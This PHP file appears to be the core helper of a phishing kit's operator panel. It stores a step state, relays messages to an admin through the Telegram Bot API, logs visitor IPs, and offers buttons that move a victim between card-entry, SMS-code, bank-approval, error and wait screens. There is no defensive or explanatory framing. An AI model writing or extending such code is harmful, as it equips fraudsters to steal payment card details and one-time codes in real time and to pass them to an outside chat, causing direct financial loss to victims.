<?php
require_once __DIR__ . '/config.php';

function state_file(): string { return __DIR__ . '/state.json'; }

function state_get(): array {
    $f = state_file();
    if (!is_file($f)) return ['step' => 'info', 'err' => null];
    $j = json_decode((string)file_get_contents($f), true);
    return is_array($j) ? $j : ['step' => 'info', 'err' => null];
}

function state_set(string $step, ?string $err = null): void {
    file_put_contents(state_file(), json_encode(['step' => $step, 'err' => $err]));
}

function tg_api(string $method, array $params = []): array {
    $url = 'https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method;
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query($params),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 10,
    ]);
    $res = curl_exec($ch);
    $err = curl_error($ch);
    curl_close($ch);
    if ($res === false) return ['ok' => false, 'error' => $err];
    return json_decode($res, true) ?: ['ok' => false];
}

function tg_send(string $text, ?array $kb = null): void {
    $p = ['chat_id' => ADMIN_ID, 'text' => $text, 'parse_mode' => 'HTML'];
    if ($kb) $p['reply_markup'] = json_encode($kb);
    tg_api('sendMessage', $p);
}

function tg_kb(): array {
    return ['inline_keyboard' => [
        [['text' => '📄 Info', 'callback_data' => 'info'],
         ['text' => '💳 Card', 'callback_data' => 'card']],
        [['text' => '❌ Card Err', 'callback_data' => 'err_card'],
         ['text' => '📱 SMS', 'callback_data' => 'sms']],
        [['text' => '❌ SMS Err', 'callback_data' => 'err_sms'],
         ['text' => '✅ Approval', 'callback_data' => 'approval']],
        [['text' => '❌ Approval Err', 'callback_data' => 'err_approval'],
         ['text' => '⏳ Wait', 'callback_data' => 'wait']],
    ]];
}

function client_ip(): string {
    return $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
}

function panel_link(): string {
    return BASE_URL . 'bot.php?chat=' . ADMIN_ID;
}